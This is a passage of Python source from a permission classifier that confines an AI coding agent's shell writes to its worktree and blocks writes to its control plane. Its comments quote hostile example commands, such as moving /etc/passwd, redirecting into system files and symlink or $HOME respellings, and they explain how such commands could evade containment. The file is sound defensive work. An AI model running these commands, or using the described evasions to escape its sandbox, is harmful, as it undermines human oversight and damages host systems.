        # untouched, only `_denial_is_terminal` can flip True→False here.
        if (
            for_lethality
            and kind == "bash-mkdir"
            and ("$(" in seg or "`" in seg)
        ):
            subst_tokens = _subst_aware_word_split(seg)
            if subst_tokens is None:
                # Unbalanced substitution — operand unevaluable → survivable.
                continue
            subst_dests = [t for t in subst_tokens[1:] if not t.startswith("-")]
            if subst_dests:
                dests = subst_dests
        for dest in dests:
            if kind == "bash-mkdir" and _is_sanctioned_tmp_scratch(
                dest, command, for_lethality=for_lethality
            ):
                continue
            # cpp#195 (both the original fix and this follow-up): `bash-git-
            # show-redirect` (cpp#35/#128, `git show <ref>:<path> >`, predates
            # cpp#155's generalization of redirect write-kinds) shares the
            # EXACT same per-TARGET carve-out `bash-redirect` (cpp#130/#154/
            # #155) already has — factored into one branch so the two cannot
            # re-drift the way cpp#151/#155 name as the failure mode. Before
            # this factoring, `bash-git-show-redirect` had no carve-out at all
            # (any target, including a contained `/tmp/…` one, fell straight
            # through to the containment check below and vetoed) — the
            # original cpp#195 fix added a narrower, standalone `/tmp` carve
            # for it, but a SEPARATE bug meant it never fired for the real
            # mika#2471 command: `_extract_write_destinations`'s git-show
            # branch used an anchored single-target regex that only ever
            # captured the LAST redirect on the line, so
            # `… > /tmp/ck_home_main.rs 2>/dev/null` extracted ONLY
            # `/dev/null` — a target that had no `/dev/null` carve-out for
            # this write-kind either, and stayed vetoed as "resolves outside
            # the worktree". Fixed at both points: extraction now reuses
            # `_segment_redirect_targets` (below, same as `bash-redirect`) so
            # EVERY target on the line is walked, and each one is carved out
            # independently here — the aggregate is non-terminal SSI EVERY
            # target is individually non-lethal; one genuinely out-of-
            # worktree, non-/tmp, non-/dev/null target anywhere on the line
            # still vetoes the whole segment.
            if kind in ("bash-redirect", "bash-git-show-redirect"):
                if dest == "/dev/null":
                    # Inert sink (cpp#130) — writes nowhere, so it is not a
                    # containment question at all. Mirrors the exemption
                    # `is_tier3_dangerous_for_lethality`'s `_STDOUT_DEVNULL_RE`
                    # strip already grants; without it, `grep … >/dev/null`
                    # would regress from non-terminal to a hard destination
                    # veto the moment this write-kind existed.
                    continue
                if _is_lexically_disqualified_redirect_target(dest):
                    # `~`/leading-`$`/`..`/bad-charset/bare-`$` operands are
                    # rejected OUTRIGHT, before ever calling
                    # `is_within_project` — the SAME disqualifier set
                    # `_is_contained_redirect_target` has always used (cpp#154
                    # plan D3). That call is load-bearing here specifically:
                    # `is_within_project` treats `~` and `$VAR` as ordinary
                    # path TEXT (Python does no shell expansion), so
                    # `Path(cwd) / "~/x"` resolves to a same-named
                    # subdirectory INSIDE the worktree and would wrongly read
                    # as contained — exactly the class bash itself would
                    # expand to the real home directory or an unpredictable
                    # value. Failing closed here, before `is_within_project`
                    # ever runs, is what keeps `> ~/x` and `> $VAR/x` vetoed
                    # — for the REFUSAL, i.e. whenever ``for_lethality`` is
                    # ``False`` (every pre-existing caller): unconditional.
                    #
                    # cpp#201: when the ONLY caller that asks the LETHALITY
                    # question (`_denial_is_terminal`, via `for_lethality=
                    # True`) reaches an operand disqualified specifically
                    # because it is rooted at a variable THIS SAME COMMAND
                    # assigned from `mktemp`'s own output
                    # (`_is_mktemp_scratch_redirect_target`, `tier1.py` —
                    # same predicate `is_tier3_dangerous_for_lethality`'s own
                    # redirect-stripping now uses, so the two cannot drift),
                    # this segment's write is not treated as an independent
                    # lethality veto: `mktemp`'s own contract makes this one
                    # named idiom a known-scratch write. The REFUSAL is
                    # untouched — `policy.evaluate`'s default-deny already
                    # denied the command before this function ever runs, and
                    # every other caller keeps getting the string. A target
                    # disqualified for any OTHER reason — `~`, `..`, bad
                    # charset, or a `$`-bearing operand NOT traced to a
                    # same-command `mktemp` assignment (`$HOME`, `${HOME}`,
                    # `$OLDPWD`, `$(whoami)`, a bare `$`) — still returns the
                    # veto reason under `for_lethality=True` too; a blanket
                    # "any `$`" exemption was tried and rejected because it
                    # regresses the ratified `$HOME`-stays-terminal invariant
                    # (cpp#154 D3 / cpp#157) — see
                    # `_is_mktemp_scratch_redirect_target`'s block comment.
                    # cpp#272: the mktemp carve's derived-scratch twin — a
                    # redirect target rooted at a variable that (LAST-WINS,
                    # transitively, reads-only) roots at a recognized scratch:
                    # `/tmp` (cpp#266), `$(mktemp -d)` (cpp#270), or the
                    # repo-prescribed worktree `.pilot-scratch/` /
                    # `$PWD/.pilot-scratch/` root. The SAME resolver the `bash-
                    # mkdir` transitive carve uses (`_value_roots_at_scratch`),
                    # so a var reassigned OUT of scratch stays terminal and
                    # admission is byte-identical (for_lethality-gated). `$HOME`,
                    # `..`-tails, and non-scratch roots fall through, vetoed.
                    if for_lethality and (
                        _is_mktemp_scratch_redirect_target(command, dest)
                        or _is_transitive_ce_scratch_redirect_target(
                            command, dest, cwd
                        )
                    ):
                        continue
                    return (
                        f"redirect destination {dest!r} is not a literal "
                        "contained path — not lexically under /tmp/ or "
                        "worktree-relative (denied fail-closed)"
                    )
                if dest.startswith("/tmp/"):
                    # Sanctioned /tmp scratch (cpp#143/#154/#155) — the SAME
                    # lexical exception `_redirect_destination_veto_reason`
                    # already grants for the lethality question, reused here
                    # verbatim (`_is_contained_redirect_target` + the `/tmp/`
                    # prefix) so the two never drift. This is what keeps
                    # `echo hi > /tmp/scratch` and the `$n`-suffixed /tmp
                    # targets of cpp#154's founding mkdir-loop incident
                    # (`/tmp/2158bodies/$n.md`) un-vetoed here. Deliberately
                    # kept LEXICAL, not resolved (cpp#143/#150/#155) — see
                    # `_is_lexically_disqualified_redirect_target`'s
                    # docstring.
                    continue
                # (cpp#176) Everything else — a worktree-relative target, OR
                # an ABSOLUTE target that is not disqualified above and is
                # simply not lexically under `/tmp/` — is a worktree-
                # containment CANDIDATE, not an automatic veto. It falls
                # through to the SAME `is_within_project` resolution
                # cp/mv/mkdir/git-show already use just below: symlink-aware,
                # bounded to the worktree, so an absolute path that actually
                # RESOLVES inside the worktree (a build writing to its own
                # absolute worktree path, e.g. mika#1719) is allowed, while a
                # symlink crafted to resolve OUTSIDE the worktree — or a
                # genuinely external absolute path like `/etc/passwd` — is
                # still refused by that same resolve. Before this fix, an
                # absolute-but-in-worktree target was vetoed here, above,
                # fail-closed, without ever reaching that check (PR#173/
                # cpp#155 regression, claude-pilot#176).
            # cpp#209: extends cpp#201's mktemp-scratch carve-out (write-kind
            # `bash-redirect`) to the cp/mv DESTINATION-ARGUMENT write-kind
            # (`bash-cp-mv`) — the residual class cpp#201 named but did not
            # close (cpp#201 scoped to redirects only). LETHALITY ONLY, gated
            # tightly on ``for_lethality`` so the REFUSAL question (every
            # other caller, `for_lethality=False`) is completely unaffected —
            # this whole branch is a no-op unless ``for_lethality`` is
            # ``True``, and even then it only ever turns a would-be veto into
            # a non-veto for the ONE named idiom cpp#201 already recognizes:
            # a `bash-cp-mv` destination rooted at a variable THIS SAME
            # COMMAND assigned from `mktemp`'s own output
            # (`_is_mktemp_scratch_redirect_target`, `tier1.py` — reused
            # verbatim, not reimplemented). `$HOME`, `${HOME}`, `$OLDPWD`,
            # `$(whoami)`, a bare `$`, `~`, and a traversal riding a
            # legitimate scratch-var prefix (a `..` in the tail) all fail
            # `_is_mktemp_scratch_redirect_target` and fall straight through
            # to the unmodified `is_within_project` check below, exactly as
            # before — cpp#154 D3's anti-respelling invariant is not touched.
            #
            # Why this is checked BEFORE `is_within_project` rather than
            # folded into the `bash-redirect`/`bash-git-show-redirect` branch
            # above: unlike a redirect target, `_extract_cp_mv_destination`
            # already shlex-stripped any quotes, and — measured at HEAD
            # `8877dd6` (see the cpp#209 plan doc) — `is_within_project`
            # itself is what decides this destination's fate for `bash-cp-mv`
            # (there is no cwd-independent, always-terminal trigger for
            # cp/mv the way `is_tier3_dangerous_for_lethality`'s bare-`>`
            # pattern is for redirects): when `cwd` resolves, a clean
            # (non-traversing) `$VAR`-rooted relative destination is ALREADY
            # (accidentally) treated as contained by `is_within_project`
            # (Python does no shell expansion, so `"$D/"` reads as an
            # ordinary same-named subdirectory) and never reaches a veto at
            # all; when `cwd` does NOT resolve (`Path(cwd).resolve(strict=
            # True)` raising, e.g. a worktree torn down mid-session — the
            # exact fail-closed branch `is_within_project`'s own docstring
            # names), it returns `False` UNCONDITIONALLY, for every
            # destination alike, and `_denial_is_terminal` returns `True` —
            # this is the reproducible, non-vacuous trigger the cpp#209 plan
            # doc's red-before/green-after tests use (mirroring the mika#2054
            # incident: a worktree that stopped resolving mid-run). Checking
            # the mktemp-scratch idiom BEFORE `is_within_project` makes the
            # lethality verdict for this one named idiom independent of
            # whether `cwd` happens to resolve at all, rather than leaving it
            # to that accident either way.
            #
            # cpp#280 (gate-KO): the carve is the DESTINATION axis, which is
            # correct for `cp` (source is a READ) but NOT for `mv` — a `mv`
            # DELETES its source, so `mv /etc/passwd "$T/"` (T from `mktemp`)
            # MOVES a system file into scratch and must stay TERMINAL. For `mv`
            # only, require every SOURCE to be contained too
            # (`_mv_has_escaping_source`); `cp` is unaffected (the guard returns
            # ``False`` for any non-`mv` segment).
            if (
                for_lethality
                and kind == "bash-cp-mv"
                and _is_mktemp_scratch_redirect_target(command, dest)
                and not _mv_has_escaping_source(command, seg, cwd)
            ):
                continue
            # cpp#279: the DERIVED-SCRATCH twin of the mktemp cp carve just above —
            # and the cp/mv completion of the cpp#272/#273 `.pilot-scratch`/mktemp/
            # `/tmp` carve that, until now, covered only the redirect and (bare) the
            # mkdir sink. A `cp`/`mv` DESTINATION operand rooted at a variable that
            # (LAST-WINS, transitively, reads-only) roots at a recognized derived
            # scratch — `.pilot-scratch/…`, `$PWD/.pilot-scratch/…`, `$(mktemp -d)`,
            # `/tmp/…` — with a `..`-free sub-path tail is survivable, like the
            # redirect: `cp x.sh "$FAL/"`, `cp x.sh "$D/a"` (the 4617da8f death).
            # The DESTINATION is the containment axis: `_extract_cp_mv_destination`
            # already resolved it to the `-t`/`--target-directory` value or the LAST
            # positional operand, so a copy INTO scratch is carved while the SOURCE
            # (a read, broadly allowed) is not the axis — `cp /etc/passwd "$D/"`
            # copies an out-of-tree file INTO scratch and is survivable (AC3), while
            # `cp x "$D/a" /etc/` (final dest `/etc/`, out of scratch) stays TERMINAL
            # because THAT dest fails the resolver and falls to the containment
            # veto below. Uses the SAME shared resolver as the mkdir/redirect sinks
            # (`_is_transitive_ce_scratch_sink_target` → `_value_roots_at_scratch`),
            # so a var reassigned OUT of scratch stays terminal and a link creator
            # in the compound re-terminalizes the `.pilot-scratch` branch (cpp#273).
            # `for_lethality`-gated — admission (the deny) is byte-identical; only
            # `_denial_is_terminal` flips True→False. Checked BEFORE the cpp#211
            # `$`/`~` veto, which would otherwise terminalize `"$D/…"` outright.
            #
            # cpp#280 (gate-KO): the DESTINATION-is-the-containment-axis rule holds
            # for `cp` (source is a READ: `cp /etc/passwd "$D/"` survivable, AC3)
            # but NOT for `mv` — `mv` DELETES its source, so the source is itself a
            # WRITE. `mv /etc/passwd "$D/"` wrongly became survivable here; it moves
            # a system file into scratch and must stay TERMINAL. For `mv` only, the
            # carve additionally requires EVERY SOURCE to resolve in-worktree or
            # under a scratch root (`_mv_has_escaping_source`, the SAME scratch
            # resolver as the destination). `cp` is UNCHANGED (the guard is a no-op
            # for any non-`mv` segment), so all the cpp#279 cp positives hold.
            if (
                for_lethality
                and kind == "bash-cp-mv"
                and _is_transitive_ce_scratch_sink_target(command, dest, cwd)
                and not _mv_has_escaping_source(command, seg, cwd)
            ):
                continue
            # cpp#211: a `cp`/`mv` destination that (after `_extract_cp_mv_
            # destination`'s shlex quote-stripping) BEGINS with `$` or `~` is an
            # unresolved variable/tilde root — the SAME anti-respelling
            # disqualifier `_is_lexically_disqualified_redirect_target` (cpp#154
            # plan D3) already applies to redirect targets in the branch above,
            # and for the SAME reason: `is_within_project` does no shell
            # expansion, so `Path(cwd) / "$HOME/x"` (or `"~/x"`) resolves to a
            # literal same-named subdirectory INSIDE the worktree and would
            # wrongly read as CONTAINED — the exact accident that let a quoted
            # `cp x "$HOME/y"` slip through veto=None while the bare
            # `cp x $HOME/y` was refused (cpp#211 root cause 2). Failing closed
            # here, before `is_within_project`, treats the quoted form exactly
            # like the bare form. Deliberately scoped to a `$`/`~` LEADING root
            # only (not the full lexical predicate): a leading-`/` absolute
            # destination stays a worktree-containment CANDIDATE for the
            # `is_within_project` resolve below, so an absolute path that
            # actually resolves INSIDE the worktree is still admitted (cpp#176),
            # and a merely space- or charset-bearing CONTAINED name
            # (`cp x "a b"`) is not newly refused. The mktemp-scratch LETHALITY
            # carve-out above (cpp#201/#209) already `continue`d past this for
            # its one named idiom, so that survivability is unchanged; every
            # other `$`/`~`-rooted cp/mv destination is refused under BOTH the
            # REFUSAL and the LETHALITY question, matching the ratified
            # `$HOME`-stays-terminal invariant (cpp#154 D3 / cpp#157).
            if kind == "bash-cp-mv" and (
                dest.startswith("$") or dest.startswith("~")
            ):
                return (
                    f"destination {dest!r} is rooted at an unresolved "
                    "variable/tilde ($/~) — treated as not contained "
                    "(cpp#211 / cpp#154 D3 anti-respelling)"
                )
            # cpp#218 (the `mkdir` sibling of cpp#211 root cause 2): a `mkdir`
            # destination that (after `_extract_mkdir_destinations`'s shlex
            # quote-stripping) BEGINS with `$` or `~` is an unresolved
            # variable/tilde root — the SAME accident cpp#211 closed for
            # `bash-cp-mv`: `is_within_project` does no shell expansion, so
            # `Path(cwd) / "$HOME/x"` (or `"~/x"`) resolves to a literal
            # same-named subdirectory INSIDE the worktree and would wrongly read
            # as CONTAINED — exactly what let a quoted `mkdir "$HOME/x"` slip
            # through veto=None while the bare `mkdir $HOME/x` was refused (the
            # YAML lookahead denies the bare form). Failing closed here, before
            # `is_within_project`, treats the quoted form exactly like the bare
            # form. Deliberately scoped to a `$`/`~` LEADING root only (the same
            # expression cpp#211 reused, NOT the full lexical predicate whose
            # charset/`..` sub-rules would over-tighten a contained quoted
            # destination): a leading-`/` absolute destination stays a
            # worktree-containment CANDIDATE for the `is_within_project` resolve
            # below, so an absolute path that actually resolves INSIDE the
            # worktree is still admitted, and a merely space-bearing CONTAINED
            # name is not newly refused. The sanctioned `/tmp` scratch carve-out
            # above (`_is_sanctioned_tmp_scratch`, cpp#143) already `continue`d
            # past this for its named idiom, so that exception is unchanged.
            # mika#2562 correction — LETHALITY ONLY. A `mkdir` whose destination
            # is a variable that (LAST-WINS, transitively) roots at a recognized
            # `/tmp` scratch (`RUN_DIR="$SCRATCH_ROOT/…"`; `${TMPDIR:-/tmp}/…`)
            # is the canonical ce-* preamble. Pre-#218 that compound was a
            # SURVIVABLE deny (dir never created by it); cpp#218's veto made it
            # TERMINAL. `for_lethality`-gated, so this is a NO-OP on every
            # admission call (the deny is unchanged, byte-identical) and flips
            # only `_denial_is_terminal` back to survivable — same shape as the
            # cpp#201/#209 mktemp lethality carve just above. The direct-reassign
            # admission gap (`X=/tmp/ok; X=$HOME/evil; mkdir "$X"`) is a
            # pre-existing non-last-wins axis-A defect, out of scope (cpp#224).
            # cpp#279: the mkdir sink now follows a derived-scratch var WITH a
            # `..`-free sub-path (`mkdir -p "$D/a"`) via the suffix-aware
            # `_is_transitive_ce_scratch_mkdir_target` (completes the cpp#272 carve
            # the issue flagged — the mkdir transitive sink was bare-`$VAR` only).
            # It ALSO consults `_is_mktemp_scratch_redirect_target` here, the SAME
            # mktemp-var carve the cp and redirect sinks already OR in — so a
            # `$(mktemp -d)` root (which the lexical `_value_roots_at_scratch`
            # resolver does not itself recognize) is survivable through mkdir too,
            # not just cp/redirect. Same root, now consistent across every sink.
            if (
                for_lethality
                and kind == "bash-mkdir"
                and (
                    _is_transitive_ce_scratch_mkdir_target(command, dest, cwd)
                    or _is_mktemp_scratch_redirect_target(command, dest)
                )
            ):
                continue
            if kind == "bash-mkdir" and (
                dest.startswith("$") or dest.startswith("~")
            ):
                return (
                    f"destination {dest!r} is rooted at an unresolved "
                    "variable/tilde ($/~) — treated as not contained "
                    "(cpp#218 / cpp#211 / cpp#154 D3 anti-respelling)"
                )
            if not is_within_project(dest, cwd):
                return (
                    f"destination {dest!r} resolves outside the worktree "
                    "(cpp#38 symlink-traversal containment)"
                )
            if not skip_control_plane and _is_control_plane_path(dest, cwd):
                # cpp#325 / cpp#328: the ratified exceptions, each coupled to
                # its admitting rule_id (only the admission caller passes one).
                if _is_cpp325_control_plane_exception(
                    dest, cwd, seg=seg, kind=kind, rule_id=rule_id
                ):
                    continue
                return (
                    f"destination {dest!r} is on the agent control plane "
                    "(cpp#42 denylist)"
                )
    return None


def _redirect_destination_veto_reason(
    command: str, cwd: str, *, skip_control_plane: bool = False
) -> str | None:
    """The containment (cpp#38) and control-plane (cpp#42) half of cpp#154's AC1,
    for REDIRECT targets; ``None`` when every redirect target is a contained
    working file.

    Why this exists as a separate function rather than living solely in
    `_segment_write_kind`. When this function was written, `_segment_write_kind`
    classified only `cp`/`mv`, `mkdir` and `git show >`, so
    `_destination_veto_reason` had never seen a bare `>` target — measured on
    the then-current `main`: `_destination_veto_reason("echo hi > /etc/passwd",
    …)` returned ``None`` (cpp#154 plan, measurement M3). Until cpp#154 that gap
    was covered BY ACCIDENT: the blanket `>` entry in `TIER3_PATTERNS` made
    every redirect lethal, escape or not. cpp#154 removed the blanket for
    lexically contained targets and therefore had to restore, on purpose, what
    the accident was doing on purpose's behalf.

    cpp#155 CLOSED that gap (`_segment_write_kind` now also classifies a real
    file-target redirect from any verb as write-kind `bash-redirect`, and
    `_destination_veto_reason` reuses the SAME `_is_contained_redirect_target` +
    `/tmp/`-prefix exception this function grants, so the two cannot drift on
    the /tmp scratch question — see `_destination_veto_reason`'s docstring and
    its `bash-redirect` branch). `_destination_veto_reason` is now a STRICT
    SUPERSET of what this function proves for redirects: every case this
    function vetoes, `_destination_veto_reason` also vetoes. This function is
    intentionally NOT removed or merged into that one — cpp#151 B0's "one
    computation" doctrine applies to LETHALITY (`_denial_is_terminal`'s single
    verdict, which both functions feed into via `or`, so redundancy here cannot
    produce a false ALLOW), not to every internal helper that reaches it; on a
    containment-boundary PR, deleting a working, independently-tested check to
    chase that symmetry was judged not worth the blast radius. Kept as
    defense-in-depth and because it is reached from ONE MORE place
    `_destination_veto_reason` structurally cannot reach as cheaply: the whole
    RAW command text, unsegmented — see `_denial_is_terminal`, which still calls
    both.

    RESOLUTION DIRECTION IS THE WHOLE POINT. cpp#143's hard-won lesson
    (`:922-968`) is that resolving symlinks in order to GRANT an exemption is
    unsafe — a worktree symlink crafted to resolve into `/tmp` got exempted
    although the pilot never spelled `/tmp`. Resolving in order to WITHHOLD one
    carries no such hazard: the worst case is that a command stays terminal.
    So `is_tier3_dangerous_for_lethality` stays purely lexical and cwd-free
    (plan D1's corollary — its signature is untouched), and the resolve happens
    only here, only to make a refusal MORE terminal.

    Reaching this function implies every redirect target already passed
    `_is_contained_redirect_target`: a target that did not was never stripped,
    so `is_tier3_dangerous_for_lethality` returned ``True`` and the caller
    returned before getting here. The predicate is re-checked anyway rather than
    assumed — the two call sites must not be able to drift into disagreement.

    The command is masked by `_mask_quoted_redirect_chars` first (cpp#157) for
    exactly that reason. `_redirect_targets` is quote-blind, so on the RAW text a
    `>` inside quotes fabricates a phantom target — `"echo 'a>b'"` yields
    `["b'"]` — that names nothing bash will ever write to. Upstream,
    `is_tier3_dangerous_for_lethality` no longer sees that `>` at all, so without
    the mask this function would be reasoning about redirects its own caller has
    already ruled out, and the invariant stated just above would be false. The
    direction is monotone and safe: the mask can only REMOVE phantom targets,
    never add one, and a phantom target is by construction a destination where no
    byte is written. Measured on the mika#2179 incident chain, both vetoes return
    ``None`` with AND without the mask — this is for coherence, not for the
    verdict. Two components answering the same question and drifting apart is the
    exact failure mode cpp#151 B0 closed.
    """
    if not isinstance(command, str) or not command:
        return None
    command = _mask_quoted_redirect_chars(command)
    targets = _redirect_targets(command)
    if targets is None:
        return None
    for dest in targets:
        if not _is_contained_redirect_target(dest):
            # Not stripped upstream, so lethality was already decided by the
            # tier3 pattern. Nothing for this function to add.
            continue
        if dest.startswith("/tmp/"):
            # The sanctioned scratch destination, symmetric with cpp#143's
            # `mkdir` exception and with `bash-cat-heredoc-tmp`. Outside the
            # worktree by construction, and that is the point of it.
            continue
        if not is_within_project(dest, cwd):
            return (
                f"redirect destination {dest!r} resolves outside the worktree "
                "(cpp#38 symlink-traversal containment)"
            )
        if not skip_control_plane and _is_control_plane_path(dest, cwd):
            return (
                f"redirect destination {dest!r} is on the agent control plane "
                "(cpp#42 denylist)"
            )
    return None


def _dest_veto_is_contained_control_plane_only(
    command: str,
    cwd: str,
    *,
    for_lethality: bool,
    rule_id: str | None = None,
) -> bool:
    """cpp#323: whether a destination veto that the caller has ALREADY found
    stands on the control plane alone, every vetoed destination being contained
    in the worktree. ``True`` makes the refusal survivable; it never admits.

    The verdict is taken over the WHOLE command, never on the text of the veto
    reason. ``_destination_veto_reason`` returns the FIRST reason it meets, so
    ``cp a .claude/x && cp b esc/y`` (``esc`` a symlink out of the worktree)
    returns the control-plane reason although its second segment escapes. Here
    the same walks are run again with the control-plane check switched off
    (``skip_control_plane=True``): they then go past every control-plane
    destination and return a reason only for a destination vetoed for another
    cause, in any segment, in any order. ``None`` from all of them means the
    control plane was the only cause.

    Fail-closed on every axis, so a ``False`` keeps the refusal terminal:

    * a destination outside the worktree, through ``..``, an absolute path or a
      symlink (``is_within_project`` resolves), or an unresolvable ``cwd``;
    * a destination rooted at an unresolved ``$`` or ``~``, or one that cannot
      be parsed (the walks return a reason for both);
    * a ``mv`` whose SOURCE is not proven contained: a ``mv`` deletes its
      source, so ``mv /etc/passwd skills/bundled/x`` and ``mv esc/passwd
      skills/bundled/x`` (``esc`` a symlink out) write outside the worktree
      although their destination is contained. The lexical
      ``_mv_has_escaping_source`` (cpp#280) is not enough here: it reads a
      clean relative source as contained without resolving it. So each source
      must parse, carry no ``$``/``~`` root, and have a parent directory that
      RESOLVES inside the worktree (``mv`` moves the last component itself,
      without following it);
    * a command that creates a link anywhere (``ln``, ``link``, ``cp -s``,
      ``tier1._command_creates_link``, the cpp#273 guard): the resolution
      above is done before the command runs, so ``ln -s /etc .claude/l && cp
      b .claude/l/y`` would read as contained;
    * a ``cd``, ``pushd`` or ``popd`` segment: every relative destination above
      is resolved against the worktree, which a change of directory voids;
    * any other segment that is neither a write the walks model
      (``_segment_write_kind``, or a sed ``w``) nor a segment tier1 itself
      reads as safe (``_is_safe_sub_command``). The walks see only the writes
      they model; ``cp a .claude/x; tee /etc/x < f`` would otherwise be spared
      on the strength of its first segment while its second writes outside.
      An unmodelled writer ALONE is non-terminal on ``main`` and stays so
      (the residual gap named in the doctrine block above
      ``_denial_is_terminal``); next to a control-plane write it keeps the
      refusal terminal, as before cpp#323;
    * a non-string or empty command.

    ``for_lethality`` and ``rule_id`` are passed through so the walks are the
    ones the caller's own veto came from: ``True`` on the refusal path
    (``_denial_is_terminal``), ``False`` with the admitting ``rule_id`` on the
    admission path.
    """
    if not isinstance(command, str) or not command:
        return False
    if _command_creates_link(command):
        return False
    if not _segments_are_modelled_or_read_only(command, cwd):
        return False
    if (
        _destination_veto_reason(
            command,
            cwd,
            for_lethality=for_lethality,
            rule_id=rule_id,
            skip_control_plane=True,
        )
        is not None
    ):
        return False
    # The sed `w` walk (cpp#230) runs inside `_destination_veto_reason` when
    # `for_lethality` is set, with the same `skip_control_plane`.
    if _redirect_destination_veto_reason(command, cwd, skip_control_plane=True) is not None:
        return False
    return not any(
        _mv_has_escaping_source(command, seg, cwd)
        or not _mv_sources_resolve_inside(seg, cwd)
        for seg in _split_compound_command(command)
    )


_CPP323_DIR_CHANGE_VERBS = frozenset({"cd", "pushd", "popd"})


def _segments_are_modelled_or_read_only(command: str, cwd: str) -> bool:
    """cpp#323: every segment is a write the veto walks model, or one tier1
    reads as safe, and none changes directory. Heredoc bodies are blanked first
    (data, never commands). See ``_dest_veto_is_contained_control_plane_only``."""
    text = _blank_heredoc_bodies(command) if "<<" in command else command
    for seg in _split_compound_command(text):
        stripped = seg.strip()
        if not stripped:
            continue
        head = _LEADING_CMD_RE.match(stripped)
        if head is not None and head.group(1) in _CPP323_DIR_CHANGE_VERBS:
            return False
        if _segment_write_kind(stripped) is not None:
            continue
        if sed_write_destinations(stripped):
            continue
        if not _is_safe_sub_command(stripped, cwd):
            return False
    return True


def _mv_sources_resolve_inside(seg: str, cwd: str) -> bool:
    """cpp#323: ``True`` unless ``seg`` is a ``mv`` with a source that does not
    parse, is rooted at ``$``/``~``, or whose parent directory resolves outside
    the worktree. Non-``mv`` segments are ``True``. Resolution here only ever
    WITHHOLDS the cpp#323 benefit."""
    head = _LEADING_CMD_RE.match(seg)
    if head is None or head.group(1) != "mv":
        return True
    sources = _extract_cp_mv_sources(seg)
    if not sources:
        return False
    for src in sources:
        if src.startswith(("$", "~")):
            return False
        parent = str(Path(src).parent) or "."
        if not is_within_project(parent, cwd):
            return False
    return True


def _fire_notify(tool_name: str, detail: str, reason: str) -> None:
    """Best-effort operator notification on deny-with-notify via ``mika notify``.

    Wire-format keeps the legacy ``escalate`` decision string for back-compat
    with existing operator-authored permissions.yaml overlays; the runtime
    semantics post-cpp#20 joint 2 are deny-with-notify (no relay roundtrip,
    pilot loop halts via ``interrupt=True``). cpp#128 left this path terminal:
    an escalate exists to put a human in the loop.
    """
    from .notify import notify_escalation

    notify_escalation(f"{tool_name}: {detail}: {reason}")


def _record_decision(
    result: PermissionResult,
    *,
    tool_name: str,
    rule_id: str,
    cwd: str,
    ctx: ToolPermissionContext,
) -> PermissionResult:
    """Fire the cm#99 permission-event side-channel and return ``result``.

    Wraps every terminal return in :func:`create_permission_handler` so cm
    observes an event for each allow / deny (AC1) with the classifier rule
    that produced it. The emitter is fail-OPEN and non-blocking
    (:mod:`permission_events` — bounded queue, background worker), so this
    call is a bounded-cost no-op on the classifier's critical path even when
    cm is unreachable (AC2).

    A ``PermissionResultAllow`` maps to wire ``"allow"``; a
    ``PermissionResultDeny`` maps to wire ``"deny"``. AskUserQuestion answers
    are structurally ``PermissionResultAllow`` (they carry the answers dict
    as ``updated_input``) and therefore emit as ``allow``.

    The wire's ``terminal`` field (cpp#151 B0) is DERIVED from the result object
    rather than passed in: it is read off the very ``PermissionResultDeny`` the
    SDK is about to receive, so the audit corpus and the runtime cannot say
    different things about the same refusal, at any site, ever. ``None`` on the
    allow paths, where lethality is not applicable.
    """
    decision = "allow" if isinstance(result, PermissionResultAllow) else "deny"
    terminal = result.interrupt if isinstance(result, PermissionResultDeny) else None
    permission_events.emit(
        tool_name=tool_name,
        decision=decision,
        rule_id=rule_id,
        cwd=cwd,
        tool_use_id=ctx.tool_use_id or "",
        agent_id=ctx.agent_id,
        terminal=terminal,
    )
    return result


# ── cpp#257: Agent dispatch model-inherit guard ──────────────────────────────
#
# A pilot session runs on a large-context model (the pilot logs
# ``[init] ... model claude-opus-5[1m]`` — a 1M-token window). A CE skill
# (ce-code-review's multi-agent depth gate on a large diff, or ce-simplify-code)
# then dispatches a subagent via the ``Agent`` tool and FORCES a smaller-window
# model (``model: "sonnet"`` / ``"haiku"``, 200k). The subagent loads the mika
# project/base context (CLAUDE.md + skills + tool schemas + system prompt),
# which ALREADY exceeds 200k, so the dispatch fails ``Prompt is too long``
# REGARDLESS of the prompt body — a one-word probe fails too. The quality gate
# (which must never be skipped) then falls back to an in-session pass: it
# degrades SILENTLY (cpp#257, mika#2606).
#
# The minimal, samidarko-ratified harness guard: when an ``Agent``/``Task``
# dispatch forces a model whose context window is STRICTLY SMALLER than the
# session model's, REWRITE the dispatch to drop the override so it INHERITS the
# session model — whose window is large enough to carry the base context, which
# is what makes the >200k-base dispatch fit. We never upgrade, never rewrite a
# same-or-larger request, and touch no other tool (Bash admission/lethality is
# untouched). The ROOT fix lives in the CE plugin (a skill should not force a
# small-window model for a context-inheriting dispatch) and is a separate,
# out-of-scope cross-repo change; this guard is the harness-side backstop.
#
# NOTE: this guard only acts if the ``Agent`` dispatch routes through
# ``can_use_tool`` (cf. docs/solutions/tooling-decisions/
# harness-runtime-tools-bypass-can-use-tool.md — some harness primitives do
# not). The cpp#257 probe observed the ``Agent`` call in the permission stream,
# so it does.

# Tool names the SDK uses for subagent dispatch. ``Agent`` is the current name
# (observed in the cpp#257 transcripts); ``Task`` is the legacy alias, kept for
# compat across SDK minors.
_SUBAGENT_DISPATCH_TOOLS: frozenset[str] = frozenset({"Agent", "Task"})

# Context-window sizes (tokens) inferred from a model id or short alias.
#
# The classification is a RELATIVE ordering for the guard's "is the forced model
# a strictly-smaller-context model than the session's" question — not a precise
# token count. Three tiers:
#
# * ``[1m]`` beta suffix → 1M window on ANY base model (the Claude Code / pilot
#   explicit 1M-context opt-in, e.g. ``claude-opus-5[1m]``, ``sonnet[1m]``).
#   Checked first so the suffix wins regardless of base family.
# * ``opus`` (with OR without ``[1m]``) → the large-context tier. Opus is the
#   pilot's designated large-context session model (its native window is 1M —
#   see docs/solutions), and a plain ``claude-opus-5`` session dispatching a
#   forced ``sonnet``/``haiku`` is EXACTLY the cpp#257 failure shape. cpp#257
#   gate note: classifying plain ``claude-opus-5`` at the small 200k tier made a
#   ``sonnet`` override look "not smaller" and suppressed the rewrite — so opus
#   is the large tier whether or not the ``[1m]`` suffix is present.
# * ``sonnet`` / ``haiku`` WITHOUT the ``[1m]`` opt-in → the 200k small tier
#   (the harness default context window without the beta; the forced
#   ``model: "sonnet"`` of the cpp#257 report runs here and fails "Prompt is too
#   long" on a >200k base context).
_MODEL_WINDOW_1M: int = 1_000_000
_MODEL_WINDOW_DEFAULT: int = 200_000


def _model_context_window(model: str | None) -> int | None:
    """Best-effort context-window (tokens) for a model id or alias.

    Returns ``None`` when the model is unknown/unparseable — the caller then
    falls back to the known-small heuristic rather than guessing a size.
    """
